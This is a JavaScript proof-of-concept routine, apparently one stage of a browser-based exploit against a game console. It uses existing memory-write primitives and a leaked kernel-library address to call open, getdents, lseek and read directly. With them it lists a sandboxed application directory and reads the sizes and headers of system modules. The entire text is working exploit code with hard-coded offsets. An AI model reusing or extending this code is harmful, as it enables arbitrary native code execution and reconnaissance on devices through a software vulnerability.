// Find a plain-ELF mapped library: list common_ex and the app root, and try
// libSceNKWebKit.sprx in likely locations (size + first 4 bytes).
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const d0 = malloc(0x1000), d1 = malloc(0x1000), d2 = malloc(0x1000), d3 = malloc(0x1000);
  const h0 = malloc(0x10), h1 = malloc(0x10), h2 = malloc(0x10);
  const open = S(0x1bed0), getdents = S(0x1d550), lseek = S(0x1cf50), read = S(0x1b8d0);

  const windows = (tag, addr) => {
    const out = [];
    for (let i = 0; i < 10; i++) out.push({ tag: tag + '_' + i, addr: addr + i * 64, length: 64 });
    return out;
  };
  globalThis.PROBE_OUTPUTS = [
    ...windows('cx0', d0), ...windows('cx1', d1),
    ...windows('root0', d2), ...windows('root1', d3),
    { tag: 'h_nk_cx', addr: h0, length: 16 },
    { tag: 'h_nk_root', addr: h1, length: 16 },
    { tag: 'h_cit_cx', addr: h2, length: 16 },
  ];

  return [
    { address: open, args: [str('/RY4BD8rpuW/common_ex'), 0, 0], tag: 'o_cx' },
    { address: getdents, args: [5, d0, 0x1000], tag: 'gd_cx0' },
    { address: getdents, args: [5, d1, 0x1000], tag: 'gd_cx1' },
    { address: open, args: [str('/RY4BD8rpuW'), 0, 0], tag: 'o_root' },
    { address: getdents, args: [8, d2, 0x1000], tag: 'gd_root0' },
    { address: getdents, args: [8, d3, 0x1000], tag: 'gd_root1' },
    { address: open, args: [str('/RY4BD8rpuW/common_ex/libSceNKWebKit.sprx'), 0, 0], tag: 'o_nk_cx' },
    { address: lseek, args: [9, 0, 2], tag: 'nk_cx_size' },
    { address: lseek, args: [9, 0, 0], tag: 'nk_cx_seek' },
    { address: read, args: [9, h0, 4], tag: 'nk_cx_hdr' },
    { address: open, args: [str('/RY4BD8rpuW/libSceNKWebKit.sprx'), 0, 0], tag: 'o_nk_root' },
    { address: lseek, args: [10, 0, 2], tag: 'nk_root_size' },
    { address: lseek, args: [10, 0, 0], tag: 'nk_root_seek' },
    { address: read, args: [10, h1, 4], tag: 'nk_root_hdr' },
    { address: open, args: [str('/RY4BD8rpuW/common_ex/citroncore.elf'), 0, 0], tag: 'o_cit_cx' },
    { address: lseek, args: [11, 0, 2], tag: 'cit_cx_size' },
    { address: lseek, args: [11, 0, 0], tag: 'cit_cx_seek' },
    { address: read, args: [11, h2, 4], tag: 'cit_cx_hdr' },
  ];
}
